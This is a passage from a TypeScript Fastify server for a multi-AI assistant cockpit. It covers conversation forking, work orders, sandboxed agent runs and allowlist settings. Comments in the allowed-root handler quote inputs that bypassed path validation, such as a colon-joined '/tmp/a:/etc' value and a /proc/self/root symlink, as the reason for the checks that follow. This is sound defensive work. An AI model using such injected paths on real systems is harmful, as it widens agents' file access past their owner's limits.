      return reply.code(400).send({ ok: false, error: "Conversation vide : rien à résumer." });
    }
    const resume = summarizeTurns(turns);
    if (!resume) {
      return reply.code(400).send({ ok: false, error: "Résumé impossible." });
    }

    const suite = createConversation(
      `${conv.title} — suite`,
      conv.mode as "direct" | "group" | "debate" | "discussion",
      conv.project_id ?? null,
      conv.assistant_id ?? null, // la suite reste avec le même assistant
    );
    const amorce = insertMessage({
      conversation_id: suite.id,
      role: "user",
      author_id: "user",
      author_name: "Vous",
      tier: 1,
      content: resume.content,
      status: "done",
      // Plan v3 2.5 — le résumé reprend des réponses issues d'une pièce jointe : la suite reste confinée.
      meta: derivesFromAttachment(source) ? { from_attachment: true } : undefined,
    });
    if (conv.context_path) {
      updateConversation(suite.id, { contextPath: conv.context_path });
    }
    insertAuditEvent("conversation.summarize_restart", "user", {
      from: id,
      to: suite.id,
      turns: turns.length,
      resume_chars: resume.content.length,
    });
    return reply.send({ ok: true, conversation: suite, message: amorce });
  });

  // Spec 005 — « Repartir d'ici » : nouvelle conversation qui reprend le fil
  // jusqu'au message visé (inclus). Copie, pas d'arbre : l'origine reste intacte.
  // `before: true` coupe avant lui : « Relancer » et « Corriger la demande »
  // renvoient ensuite cette demande, ou sa version corrigée.
  app.post("/api/conversations/:id/fork", async (req, reply) => {
    const { id } = req.params as { id: string };
    const conv = getConversation(id);
    if (!conv) return reply.code(404).send({ ok: false, error: "Conversation introuvable" });
    const { messageId, before } = (req.body ?? {}) as { messageId?: unknown; before?: unknown };
    if (typeof messageId !== "string" || messageId.length === 0) {
      return reply.code(400).send({ ok: false, error: "messageId requis" });
    }
    if (before !== undefined && typeof before !== "boolean") {
      return reply.code(400).send({ ok: false, error: "before doit être un booléen" });
    }
    const source = listMessages(id);
    const at = source.findIndex((m) => m.id === messageId);
    if (at < 0) {
      return reply.code(400).send({ ok: false, error: "Ce message n'appartient pas à la conversation" });
    }
    const copied = before === true ? at : at + 1;

    const variante = createConversation(
      variantTitle(conv.title),
      conv.mode as "direct" | "group" | "debate" | "discussion",
      conv.project_id ?? null,
      conv.assistant_id ?? null, // la suite reste avec le même assistant
    );
    if (conv.context_path) {
      updateConversation(variante.id, { contextPath: conv.context_path });
    }
    for (const m of source.slice(0, copied)) {
      // Findings Codex : (1) `meta.workflow_id` garderait des boutons actifs sur le
      // workflow de la conversation source → retiré de la copie ; (2) seuls les
      // statuts transitoires deviennent `done`, un message `error` reste `error`
      // (l'orchestrateur et les ordres de travail ne retiennent que les `done`).
      const meta: Record<string, unknown> = { ...(m.meta ?? {}) };
      delete meta.workflow_id;
      insertMessage({
        conversation_id: variante.id,
        role: m.role,
        author_id: m.author_id,
        author_name: m.author_name,
        tier: m.tier,
        round: m.round,
        content: m.content,
        status: m.status === "streaming" || m.status === "pending" ? "done" : m.status,
        meta,
        thinking: m.thinking,
      });
    }
    insertAuditEvent("conversation.fork", "user", {
      from: id,
      to: variante.id,
      message_id: messageId,
      before: before === true,
      copied,
    });
    return reply.send({
      ok: true,
      // Relue après la pose du contexte : l'objet de createConversation ne le porte pas.
      conversation: getConversation(variante.id) ?? variante,
      copied,
      from: { conversationId: id, messageId },
    });
  });

  app.get("/api/conversations/:id", async (req, reply) => {
    const { id } = req.params as { id: string };
    const conv = getConversation(id);
    if (!conv) return reply.code(404).send({ error: "Conversation introuvable" });
    const messages = listMessages(id).map((m) => {
      const partial = m.status === "streaming" ? livePartials.get(m.id) : undefined;
      return partial === undefined ? m : { ...m, content: partial };
    });
    // `running` : un tour est réellement actif (le client réaffiche « Arrêter »), à ne pas déduire du statut en base.
    return { conversation: conv, messages, running: discussionControllers.has(id) };
  });

  // v0.2.1 — Dossier de contexte par conversation (les participants lisent
  // les fichiers réels en lecture seule pendant le débat).
  app.post("/api/conversations/:id/context", async (req, reply) => {
    const { id } = req.params as { id: string };
    const { path } = (req.body ?? {}) as { path?: string | null };

    if (path === null || (typeof path === "string" && path.trim() === "")) {
      // Effacement du contexte
      const ok = setContextPath(id, null);
      if (!ok) return reply.code(404).send({ error: "Conversation introuvable" });
      insertAuditEvent("conversation.context.clear", "user", { conversationId: id });
      return { ok: true, contextPath: null };
    }
    if (typeof path !== "string") {
      return reply.code(400).send({ error: "path doit être une chaîne ou null." });
    }
    const validation = validateContextPath(path);
    if (!validation.ok) {
      return reply.code(400).send({ ok: false, error: validation.error });
    }
    const ok = setContextPath(id, validation.canonical);
    if (!ok) return reply.code(404).send({ error: "Conversation introuvable" });
    // Audit : on ne persiste que le basename + un hash du chemin canonique
    // (pas le chemin complet en clair, audit Codex).
    insertAuditEvent("conversation.context.set", "user", {
      conversationId: id,
      basename: basename(validation.canonical),
      pathHash: createHash("sha256").update(validation.canonical).digest("hex").slice(0, 16),
    });
    return { ok: true, contextPath: validation.canonical };
  });

  app.post("/api/workorder", async (req) => {
    const b = (req.body ?? {}) as {
      conversationId?: string;
      projectPath?: string;
      executor?: string;
      connectorId?: string;
      isolation?: string;
    };
    if (!b.conversationId) return { ok: false, errors: ["conversationId requis"] };
    const projectPath = typeof b.projectPath === "string" ? b.projectPath.trim() : "";
    if (!projectPath) {
      return {
        ok: false,
        errors: ["Dossier projet cible requis. Choisis un dossier autorisé avant de générer."],
      };
    }
    if (b.executor && !WORK_ORDER_EXECUTORS.includes(b.executor)) {
      return { ok: false, errors: [`Exécutant indisponible : ${b.executor}`] };
    }
    // Garde allowlist AVANT la génération : sans elle, on dépensait un appel
    // LLM pour produire un work order condamné à mourir en « ÉCHEC » au run
    // (audit UI 2026-08-10, P0 #1). Message actionnable, pas un 400 nu.
    if (projectPath) {
      const target = projectPath;
      if (!existsSync(target)) {
        return { ok: false, errors: [`Le dossier « ${target} » n'existe pas sur le serveur.`] };
      }
      if (!isPathAllowed(target)) {
        const roots = allowedRoots();
        return {
          ok: false,
          errors: [
            roots.length === 0
              ? `Aucun dossier autorisé. Ajoute « ${target} » dans Réglages → Dossiers autorisés avant de générer.`
              : `Chemin « ${target} » hors allowlist. Dossiers autorisés : ${roots.join(", ")}. ` +
                `Ajoute-le dans Réglages → Dossiers autorisés.`,
          ],
        };
      }
    }
    return generateWorkOrder(b.conversationId, {
      projectPath,
      executor: b.executor,
      connectorId: b.connectorId,
      isolation: b.isolation,
    });
  });

  app.get("/api/workorder/:id", async (req, reply) => {
    const { id } = req.params as { id: string };
    const row = getWorkOrder(id);
    if (!row) return reply.code(404).send({ error: "Work order introuvable" });
    return { row, payload: JSON.parse(row.payload) as unknown };
  });

  app.get("/api/conversations/:id/workorder", async (req, reply) => {
    const { id } = req.params as { id: string };
    if (!getConversation(id)) return reply.code(404).send({ ok: false, error: "Conversation introuvable" });
    const row = latestConversationWorkOrder(id);
    if (!row) return { ok: true };
    const workOrder: unknown = JSON.parse(row.payload);
    if (!validateWorkOrder(workOrder).ok) return reply.code(422).send({ ok: false, error: "Le plan enregistré est invalide." });
    const generator = listMessages(id).find((m) => m.meta.workOrderId === row.id)?.meta.generator;
    return { ok: true, row, workOrder, generator };
  });

  // Wrapping try/catch sur les routes idempotentes (audit Antigravity P1 #2) :
  // si une exception non catchée fuit avant completeIdempotency, la clé reste
  // bloquée en 'pending' → tout rejeu reçoit 425 in-flight pendant 24h.
  // Pattern : completeIdempotency en 500 dans le catch, puis rethrow pour
  // laisser Fastify formater la réponse 500.
  app.post("/api/workorder/:id/decision", async (req, reply) => {
    const idem = await reserveIdempotency(req, reply);
    if (!idem.proceed) return reply;
    try {
      const { id } = req.params as { id: string };
      const { decision } = (req.body ?? {}) as { decision?: string };
      if (decision !== "approved" && decision !== "rejected") {
        const response = { error: "Décision invalide (approved|rejected)" };
        completeIdempotency(idem.key, response, 400);
        return reply.code(400).send(response);
      }
      const ok = decideWorkOrder(id, decision);
      if (!ok) {
        // Transition refusée : WO pas en statut 'draft' (déjà décidé / consommé).
        const response = {
          ok: false,
          error: "Décision déjà prise — un work order n'est décidable qu'en statut 'draft'.",
        };
        completeIdempotency(idem.key, response, 409);
        return reply.code(409).send(response);
      }
      log("event", { workOrder: id, decision });
      insertAuditEvent("workorder.decision", "user", { workOrderId: id, decision });
      // Consultatif, gate workorder.policy.enabled (OFF par défaut) : audite le
      // verdict du Policy Engine sans jamais modifier la décision humaine.
      if (decision === "approved") auditWorkOrderPolicy(id);
      const response = { ok: true };
      completeIdempotency(idem.key, response, 200);
      return response;
    } catch (err) {
      // Audit Codex (post-Antigravity) : on NE rethrow PAS, sinon Fastify
      // formate son propre payload 500 (statusCode/error/message), différent
      // de ce qu'on cache via completeIdempotency → les rejeux reçoivent un
      // body distinct du 1er hit, ce qui casse la sémantique idempotente.
      // On send manuellement le même body que celui mis en cache.
      const errResponse = { ok: false, error: "Erreur interne", details: String(err) };
      completeIdempotency(idem.key, errResponse, 500);
      log("event", { msg: "idempotent handler exception", route: req.url, err: String(err) });
      return reply.code(500).send(errResponse);
    }
  });

  // L'exécutant est celui inscrit dans le work order approuvé (pas d'override).
  // Idempotency-Key obligatoire et réservée avant effet (audit Codex v0.2.0).
  app.post("/api/executor/run", async (req, reply) => {
    const idem = await reserveIdempotency(req, reply);
    if (!idem.proceed) return reply;
    try {
      const { workOrderId } = (req.body ?? {}) as { workOrderId?: string };
      if (!workOrderId) {
        const response = { ok: false, error: "workOrderId requis" };
        completeIdempotency(idem.key, response, 400);
        return reply.code(400).send(response);
      }
      const result = await startExecution(workOrderId, (event) => broadcast(
        event.type === "executor.log" || event.type === "executor.status" ? { ...event, workOrderId } : event,
      ));
      const status = result.ok ? 200 : 400;
      completeIdempotency(idem.key, result, status);
      return reply.code(status).send(result);
    } catch (err) {
      // Audit Codex (post-Antigravity) : on NE rethrow PAS, sinon Fastify
      // formate son propre payload 500 (statusCode/error/message), différent
      // de ce qu'on cache via completeIdempotency → les rejeux reçoivent un
      // body distinct du 1er hit, ce qui casse la sémantique idempotente.
      // On send manuellement le même body que celui mis en cache.
      const errResponse = { ok: false, error: "Erreur interne", details: String(err) };
      completeIdempotency(idem.key, errResponse, 500);
      log("event", { msg: "idempotent handler exception", route: req.url, err: String(err) });
      return reply.code(500).send(errResponse);
    }
  });

  app.post("/api/executor/cancel", async (req, reply) => {
    const idem = await reserveIdempotency(req, reply);
    if (!idem.proceed) return reply;
    try {
      const { runId } = (req.body ?? {}) as { runId?: string };
      if (!runId) {
        const response = { ok: false, error: "runId requis" };
        completeIdempotency(idem.key, response, 400);
        return reply.code(400).send(response);
      }
      const result = cancelExecution(runId);
      const status = result.ok ? 200 : 400;
      completeIdempotency(idem.key, result, status);
      return reply.code(status).send(result);
    } catch (err) {
      // Audit Codex (post-Antigravity) : on NE rethrow PAS, sinon Fastify
      // formate son propre payload 500 (statusCode/error/message), différent
      // de ce qu'on cache via completeIdempotency → les rejeux reçoivent un
      // body distinct du 1er hit, ce qui casse la sémantique idempotente.
      // On send manuellement le même body que celui mis en cache.
      const errResponse = { ok: false, error: "Erreur interne", details: String(err) };
      completeIdempotency(idem.key, errResponse, 500);
      log("event", { msg: "idempotent handler exception", route: req.url, err: String(err) });
      return reply.code(500).send(errResponse);
    }
  });

  // Résultat d'un run sandbox : le diff réel produit dans le worktree isolé,
  // en attente de décision. C'est ce que Bibi relit avant d'appliquer.
  app.get<{ Params: { runId: string } }>("/api/executor/runs/:runId/sandbox", async (req, reply) => {
    const state = getSandboxState(req.params.runId);
    if (!state) {
      return reply.code(404).send({ ok: false, error: "Aucun résultat sandbox pour ce run." });
    }
    return reply.send({ ok: true, runId: req.params.runId, sandbox: state });
  });

  // Applique (merge --no-ff dans la branche d'origine) ou jette le worktree.
  // Seul point où le travail d'un agent atteint le dépôt : idempotent via la
  // même mécanique que run/cancel, et refusé si une décision existe déjà.
  app.post<{ Params: { runId: string } }>("/api/executor/runs/:runId/sandbox/decide", async (req, reply) => {
    const idem = await reserveIdempotency(req, reply);
    if (!idem.proceed) return reply;
    try {
      const { decision } = (req.body ?? {}) as { decision?: string };
      if (decision !== "apply" && decision !== "discard") {
        const response = { ok: false, error: "decision doit valoir 'apply' ou 'discard'" };
        completeIdempotency(idem.key, response, 400);
        return reply.code(400).send(response);
      }
      const result = decideSandboxRun(req.params.runId, decision);
      const status = result.ok ? 200 : 400;
      completeIdempotency(idem.key, result, status);
      return reply.code(status).send(result);
    } catch (err) {
      const errResponse = { ok: false, error: "Erreur interne", details: String(err) };
      completeIdempotency(idem.key, errResponse, 500);
      log("event", { msg: "idempotent handler exception", route: req.url, err: String(err) });
      return reply.code(500).send(errResponse);
    }
  });

  app.get("/api/settings", async (req) => ({
    allowedRoots: allowedRoots(),
    // Plafond de contexte par mode, en caractères (#48). Exposé pour que l'UI
    // puisse prévenir AVANT la saturation au lieu de la constater après.
    contextBudget: Object.fromEntries(
      MODES_CONTEXTE.map((m) => [m, windowForMode(m, getSetting("context.window")).maxChars]),
    ),
    autoVerify: autoVerifyEnabled(),
    hostWorktree: hostWorktreeEnabled(),
    engineEnabled: isEngineEnabled(),
    brokerEnabled: getSetting("broker.enabled") === "1", // l'écran « À valider » ne lit pas une fonction éteinte (404)
    hostWorktreeAvailable: hostWorktreeAvailable(),
    bobyContextEnabled: isBobyContextEnabled(),
    bobyContextVerbosity: getVerbosity(),
    bobyContextMeta: getBobyContextMeta(),
    cyberMode: isCyberModeEnabled(), // mode cyber gaté (défaut OFF) — pour bandeau UI « cyber actif »
    perfMode: isPerfModeEnabled(),
    // Brief 2 v0.92.0 — boss_mode settings
    bossMode: {
      chefId: getSetting("boss_mode.chef_id") ?? "claude",
      auditorsLimit: Math.max(1, Math.min(8, Number(getSetting("boss_mode.auditors_limit")) || 5)),
    },
    // P1 #23 — préférences d'affichage persistées SERVEUR. Elles ne vivaient
    // que dans localStorage, contrairement à « Vérifier après chaque
    // exécution » : deux réglages voisins se comportaient différemment d'un
    // appareil à l'autre.
    uiPrefs: { ...readUiPrefs(), currency: readCurrencyPref(currencyUser(req)) },
    // P0 #10a — brouillon de cible des ordres de travail. Persisté côté
    // serveur EN PLUS du localStorage : la saisie survit ainsi au changement
    // d'appareil et au vidage du cache, pas seulement à la navigation.
    workOrderDraft: readWorkOrderDraft(),
    port: PORT,
  }));

  // P0 #10a — enregistre le brouillon de cible. Volontairement tolérant : un
  // brouillon n'est pas une donnée critique, il ne doit jamais faire échouer
  // une frappe. Les valeurs sont bornées pour ne pas stocker n'importe quoi.
  app.post("/api/settings/workorder-draft", async (req, reply) => {
    const b = (req.body ?? {}) as { projectPath?: unknown; executor?: unknown };
    const draft = {
      projectPath: typeof b.projectPath === "string" ? b.projectPath.slice(0, 512) : "",
      executor: WORK_ORDER_EXECUTORS.includes(String(b.executor))
        ? String(b.executor)
        : "claude-code",
    };
    setSetting("workorder.draft", JSON.stringify(draft));
    return reply.send({ ok: true, workOrderDraft: draft });
  });

  // P1 #23 — préférences d'affichage (thinking tokens). Patch partiel : un
  // champ absent n'écrase pas la valeur enregistrée.
  app.post("/api/settings/ui-prefs", async (req, reply) => {
    const b = (req.body ?? {}) as { showThinking?: unknown; shareThinking?: unknown; currency?: unknown };
    const user = currencyUser(req);
    if (!user && b.currency !== undefined) return reply.code(400).send({ ok: false, error: "utilisateur invalide" });
    const next = { ...readUiPrefs() };
    if (typeof b.showThinking === "boolean") next.showThinking = b.showThinking;
    if (typeof b.shareThinking === "boolean") next.shareThinking = b.shareThinking;
    setSetting("ui.prefs", JSON.stringify(next));
    // Devise d'affichage, par utilisateur ; "" : retour à la devise du fournisseur.
    if (user && (b.currency === null || (typeof b.currency === "string" && CURRENCIES.has(b.currency)))) {
      setSetting(`ui.currency.${user}`, b.currency ?? "");
    }
    return reply.send({ ok: true, uiPrefs: { ...next, currency: readCurrencyPref(user) } });
  });

  // Brief 2 v0.92.0 — Settings boss_mode (chef + limite auditeurs)
  app.post("/api/settings/boss-mode", async (req, reply) => {
    const b = (req.body ?? {}) as {
      chefId?: string;
      auditorsLimit?: number;
    };
    if (typeof b.chefId === "string" && b.chefId.length > 0) {
      setSetting("boss_mode.chef_id", b.chefId);
    }
    if (typeof b.auditorsLimit === "number") {
      const v = Math.max(1, Math.min(8, Math.floor(b.auditorsLimit)));
      setSetting("boss_mode.auditors_limit", String(v));
    }
    return reply.send({
      ok: true,
      bossMode: {
        chefId: getSetting("boss_mode.chef_id") ?? "claude",
        auditorsLimit: Math.max(1, Math.min(8, Number(getSetting("boss_mode.auditors_limit")) || 5)),
      },
    });
  });

  // PR71.6 — eval shim, no-op si BOBY_EVAL_MODE != "1" (la fonction guard elle-même).
  registerEvalRoutes(app);
  // PR74 — MCP Gateway (Tavily en PR74, autres adapters en PR75-78).
  registerMcpGatewayRoutes(app);
  // PR-OMEGA PR-1 v0.86.0 — Tool Gateway central API /api/tools/* + bootstrap
  registerToolsV2Routes(app);
  // v0.96 — External MCP servers (HTTP/stdio JSON-RPC) + discovery.
  registerMcpExternalRoutes(app);
  // v0.97 — Marketplace MCP snapshot local (30 entries curated, 1-clic install).
  registerMcpMarketplaceRoutes(app);
  if (!opts.labIsolated) bootstrapToolsRegistry();
  // PR-OMEGA PR-2 v0.87.0 — Multimodal media (Fal.ai primary, image + video)
  registerMediaRoutes(app);
  registerChatMediaRoutes(app, broadcast);
  // Plan v3 2.5 — pièces jointes d'une discussion (dépôt confiné, liste, retrait).
  registerConversationFileRoutes(app);
  registerConversationDataRoutes(app);
  if (!opts.labIsolated) bootstrapMediaModels();
  // PR-OMEGA PR-3 v0.88.0 — Integrations max (Slack/Telegram/Pennylane live + 9 wired)
  registerIntegrationsRoutes(app);
  if (!opts.labIsolated) bootstrapIntegrationsTools();
  // v0.97 — OAuth natif providers utiles (GitHub/Slack/Notion), PKCE + refresh chiffré.
  registerOAuthRoutes(app);
  // PR-OMEGA PR-4 v0.89.0 — Agentic workflows (custom TS, planner heuristic, executor + checkpoints + discovery)
  registerWorkflowsRoutes(app, { onApprovedDone: (id) => void answerApprovedWorkflow(id, broadcast) });
  // P1 v1 (frontier) — Boucle agentique self-healing (native function-calling).
  // Gated par setting "agentic.loop.enabled" (défaut OFF) ; test_mode = dry-run.
  registerAgenticRoutes(app);
  // Spec 007 — garde-fou gradué des runs autonomes : POST /api/settings/guard (audité).
  registerGuardRoutes(app);
  // Plan v3 2.3 — recherche plein texte dans les messages : GET /api/search.
  registerMessageSearchRoutes(app);
  // Spec 021 — écran « Fonctions » : liste fermée de réglages booléens, auditée.
  registerFeatureSettingsRoutes(app, {
    sessionFingerprint: (req) => auditSid(req.cookies?.[SESSION_COOKIE] ?? "?"),
  });
  // Boby builder — Moteur multi-IA générique (mode 'projet'). Gated engine.enabled.
  // broadcast = emit WS : approve-plan streame l'exécution post-approbation en live.
  registerEngineRoutes(app, broadcast);
  // Éditeur de code "Cursor-in-boby" : API fichiers (workspace cloisonné) + édition IA.
  registerEditorRoutes(app);
  registerProjectEditorRoutes(app);
  // P2 v1 (frontier) — Routing par intention (advisory) : POST /api/council/route.
  registerCouncilRoutes(app);
  // v0.97 — Connectors Marketplace
  registerMarketplaceRoutes(app);
  // PR-B v0.96 — Project lifecycle + templates (Kimi)
  registerProjectLifecycleRoutes(app);
  const projectBuilds = new ProjectBuildCoordinator();
  registerProjectBuildRoutes(app, projectBuilds);
  app.addHook("onClose", async () => { await projectBuilds.close(); });
  // PR-ROCKET v0.95.0 — Autonomy daemon (scan health/logs/PRs → propose workflows pending_approval)
  // Default OPT-IN : ne démarre que si setting "autonomy.daemon.enabled" = true.
  registerAutonomyRoutes(app);
  startAutonomyDaemon();
  // Spec 002 — Routines planifiées (cron → council/notify → Telegram + push).
  // Gate setting "routines.enabled" (défaut OFF) ; le tick tourne mais saute tant que OFF.
  registerRoutinesRoutes(app);
  startRoutinesScheduler();
  // Spec 006 — Questions à l'humain : liste, réponse cockpit, réglages
  // (`ask_human.enabled` et `ask_human.auto_resume`, défaut OFF).
  registerQuestionsRoutes(app);
  // Spec 019 — « Ma journée » : GET /api/day, lecture seule des sources existantes.
  registerDayRoutes(app);
  // « Je le fais moi-même » : la demande quitte la file de l'IA, prise en charge par l'utilisateur.
  registerTakeoverRoutes(app);
  registerAssistantRoutes(app);
  // Spec 025 — approbation des effets du courtier (`broker.enabled`, défaut OFF : 404) ; Origin exacte et CSRF sur les décisions.
  registerBrokerRoutes(app, { originAllowed, sessionId: (req) => req.cookies?.[SESSION_COOKIE] });
  // Spec 019 — catalogue d'outils fusionné en lecture (`tools.catalog.enabled`, défaut OFF).
  registerToolsCatalogRoutes(app);
  // Spec 019 — packs métier (`packs.enabled`, défaut OFF) : aperçu, installation, désinstallation.
  registerPacksRoutes(app);
  // PR-CLASS-INTEGRATION — distillation pipeline, gated par BOBY_CLASSROOM_ENABLED=1.
  registerClassroomRoutes(app, { isAuthed, originAllowed });
  // PR-UX-V2 — Terminal intégré (xterm.js + node-pty), gated par BOBY_TERMINAL_ENABLED=1.
  registerTerminalRoutes(app, { isAuthed, originAllowed, trackAuthedSocket });
  // PR-MEM-V2 — Mémoire massive auto-indexée (FTS5 BM25 + recency + CDC boost).
  registerMemoryV2Routes(app, { isAuthed });
  registerUserMemoryRoutes(app, { isAuthed });
  registerSitePublishRoutes(app, { isAuthed });
  registerMissionRoutes(app, { emit: broadcast, controllers: discussionControllers });
  // Spec 009 — Bibliothèque de skills : routes + balayage initial de data/skills.
  // Gate skills.enabled (défaut OFF) pour l'injection ; lecture/gestion toujours ouvertes.
  registerSkillsRoutes(app, { isAuthed });
  if (!opts.labIsolated) {
    // Bibliothèque fournie (gate skills.bundled.enabled, défaut ON) : copiée avant le
    // balayage, qui la fait naître `draft`. Un échec ne bloque pas le balayage.
    try {
      installBundledSkills();
    } catch (err) {
      log("error", { msg: "skills bundled install failed", err: String(err) });
    }
    try {
      rescanSkills();
    } catch (err) {
      log("error", { msg: "skills boot rescan failed", err: String(err) });
    }
  }
  // Usage estimé : agrégat persistant de toutes les conversations sur 7 jours UTC,
  // et jauges de crédits (`quota.update` diffusé en WebSocket).
  registerUsageRoutes(app, { isAuthed, emit: broadcast });
  // Spec 008 — pont hooks CLI → cockpit : status, réglages (gate cli_hooks.enabled, défaut OFF),
  // runs et timeline. Le socket lui-même démarre dans index.ts (il a besoin de `broadcast`).
  registerCliHooksRoutes(app);

  // Copie isolée sur abonnement : interrupteur du propriétaire ; refusé là où la cage est exigée.
  app.post("/api/settings/host-worktree", async (req, reply) => {
    const { enabled } = (req.body ?? {}) as { enabled?: unknown };
    if (typeof enabled !== "boolean") return reply.code(400).send({ ok: false, error: "champ 'enabled' (boolean) requis" });
    if (!hostWorktreeAvailable()) return reply.code(409).send({ ok: false, error: "Indisponible : ce serveur exige la cage Docker dédiée." });
    setHostWorktree(enabled);
    return { ok: true, hostWorktree: hostWorktreeEnabled() };
  });

  app.post("/api/settings/auto-verify", async (req) => {
    const { enabled } = (req.body ?? {}) as { enabled?: boolean };
    setAutoVerify(enabled === true);
    return { ok: true, autoVerify: autoVerifyEnabled() };
  });

  // PR-A v0.85.1 — toggle injection BOBY_AGENT_CONTEXT.md + verbosity + reload
  app.post("/api/settings/boby-context", async (req) => {
    const { enabled, verbosity } = (req.body ?? {}) as {
      enabled?: boolean;
      verbosity?: "compact" | "standard" | "extended";
    };
    if (typeof enabled === "boolean") setBobyContextEnabled(enabled);
    if (verbosity === "compact" || verbosity === "standard" || verbosity === "extended") {
      setVerbosity(verbosity);
    }
    return {
      ok: true,
      enabled: isBobyContextEnabled(),
      verbosity: getVerbosity(),
      meta: getBobyContextMeta(),
    };
  });

  app.post("/api/admin/reload-context", async () => {
    const meta = reloadBobyContext();
    return { ok: true, meta };
  });

  // MODE CYBER gaté (8-juin) — injection cyber conditionnelle, DÉFAUT OFF. Endpoint derrière l'auth
  // session globale (cockpit mono-utilisateur = Bibi ; un agent/connecteur n'a pas de session).
  // Toggle AUDITÉ (change la posture safety du council) : { enabled, previous_enabled }.
  app.post("/api/settings/cyber-mode", async (req) => {
    const { enabled } = (req.body ?? {}) as { enabled?: boolean };
    const previous = isCyberModeEnabled();
    if (typeof enabled === "boolean") {
      setCyberModeEnabled(enabled);
      insertAuditEvent("cyber_mode.toggle", "user", { enabled, previous_enabled: previous });
    }
    return { ok: true, cyberMode: isCyberModeEnabled() };
  });

  // PR-C v0.89.1 — Toggle Performance Mode (default ON pour user Bibi)
  app.post("/api/settings/perf-mode", async (req) => {
    const { enabled } = (req.body ?? {}) as { enabled?: boolean };
    if (typeof enabled === "boolean") setPerfModeEnabled(enabled);
    return { ok: true, perfMode: isPerfModeEnabled() };
  });

  app.post("/api/settings/allowed-root", async (req, reply) => {
    const { path } = (req.body ?? {}) as { path?: string };
    if (!path) return reply.code(400).send({ error: "path requis" });
    // Le POST écrivait sans rien valider là où le DELETE ci-dessous valide (audit
    // 2026-08-21). `:` et `\n` sont refusés EN PLUS du contrôle du DELETE : parseRoots()
    // (executor.ts) re-découpe le setting dessus, donc `{"path":"/tmp/a:/etc"}` y
    // faisait entrer `/etc` sans qu'aucune validation ne l'ait jamais vu (mesuré) —
    // c'est là qu'était l'escalade, pas dans `/` qui n'accorde rien (isPathAllowed
    // compare à `r + sep`, soit "//", qui ne préfixe aucun chemin). Un non-string
    // non vide atteignait resolve() et sortait en 500 au lieu d'un refus.
    if (typeof path !== "string" || !path.startsWith("/") || path.includes("\0") || path.includes(":") || path.includes("\n")) {
      return reply.code(400).send({ ok: false, error: "path absolu valide requis" });
    }
    // Valider la valeur TELLE QUE le stockage la relira, pas telle qu'elle arrive :
    // addAllowedRoot écrit resolve(path), et parseRoots la relit avec .trim(). Mesuré :
    // `{"path":"/ "}` franchissait un contrôle sur resolve(path) seul puis redevenait « / ».
    // realpath ensuite : un lien vers la racine (/proc/self/root) la vise sans y ressembler.
    // Une racine « / » n'est pas anodine — isPathAllowed("/") est vrai, donc « / » devient
    // un project_path valide, donc le cwd d'un agent.
    const stored = resolve(path).trim();
    let canonical: string;
    try {
      canonical = realpathSync.native(stored);
    } catch {
      // Refus, et non repli lexical : une racine inexistante n'accorde rien
      // (isPathAllowed realpath la racine et échoue), mais la déclarer permet de
      // la créer ENSUITE en lien vers « / » — mesuré, isPathAllowed("/") passe alors.
      return reply.code(400).send({ ok: false, error: "dossier introuvable" });
    }
    if (stored === "/" || canonical === "/") {
      return reply.code(400).send({ ok: false, error: "racine du système interdite" });
    }
    // Enveloppe de confinement (BOBY_ALLOWED_ROOTS_CONFINEMENT, Doppler) : une
    // racine hors enveloppe est REFUSÉE ici, avec son motif. Sans ce refus,
    // `allowedRoots()` la filtrerait quand même — mais en silence, et l'UI
    // afficherait une racine qui n'accorde rien : une allowlist qui accepte puis
    // ignore est pire qu'un refus franc.
    const motifConfinement = motifRefusConfinement(canonical);
    if (motifConfinement !== null) {
      return reply.code(400).send({ ok: false, error: motifConfinement });
    }
    addAllowedRoot(path);
    insertAuditEvent("executor.allowlist.add", "user", { path });
    return { ok: true, allowedRoots: allowedRoots() };
  });

  app.delete("/api/settings/allowed-root", async (req, reply) => {
    const { path } = (req.body ?? {}) as { path?: string };
    if (!path) return reply.code(400).send({ error: "path requis" });
    if (!path.startsWith("/") || path.includes("\0")) {
      return reply.code(400).send({ ok: false, error: "path absolu valide requis" });
    }
    const requested = resolve(path);
    let requestedCanonical: string | null = null;
    try { requestedCanonical = realpathSync.native(requested); } catch { /* racine supprimée : match lexical exact */ }
    const exactRoot = allowedRoots().find((root) => {
      if (resolve(root) === requested) return true;
      try {
        return requestedCanonical !== null && realpathSync.native(root) === requestedCanonical;
      } catch {
        return false;
      }
    });
    if (!exactRoot) {
      return reply.code(404).send({ ok: false, error: "Dossier autorisé introuvable." });
    }
    removeAllowedRoot(exactRoot);
    const auditPath = requestedCanonical ?? requested;
    insertAuditEvent("executor.allowlist.remove", "user", {
      basename: basename(auditPath),
      pathHash: createHash("sha256").update(auditPath).digest("hex").slice(0, 16),
    });
    return { ok: true, allowedRoots: allowedRoots() };
  });

  // --- Service du frontend buildé (production) ---------------------------
  const distWeb = opts.staticRoot ?? resolve(process.cwd(), "dist/web");
  if (existsSync(distWeb)) {
    await app.register(fastifyStatic, {
      root: distWeb,
      // Désactive le Cache-Control auto de @fastify/static (sinon il met
      // `max-age=0` qui laisse le navigateur servir un 304 stale).
      cacheControl: false,
      setHeaders: (reply, path) => {
        if (path.endsWith(".html") || path === distWeb) {
          // no-store = le navigateur ne stocke RIEN. Fini les cas où il
          // sert l'ancien index.html après un déploiement.
          reply.header("Cache-Control", "no-store, must-revalidate");
          reply.header("Pragma", "no-cache");
          reply.header("Expires", "0");
        } else if (path.includes("/assets/")) {
          // Hashed assets : cachables à vie sans risque.
          reply.header("Cache-Control", "public, max-age=31536000, immutable");
        }
      },
    });
  }

  return {
    app,
    broadcast,
    clients,
    discussionControllers,
    projectBuilds,
    buildHash: BUILD_HASH,
    port: PORT,
    pruneRateBuckets,
  };
}

// Réexport utile aux tests (assertions sur les helpers purs).
export {
  PUBLIC_PATHS,
  SESSION_TTL,
  SESSION_COOKIE,
  sessionCookieSecure,
  sessionCookieBaseOpts,
  canonicalize,
  bodyHashOf,
  parseSendCommand,
  parseStopCommand,
  validateContextPath,
};
export type { ClientCommand };
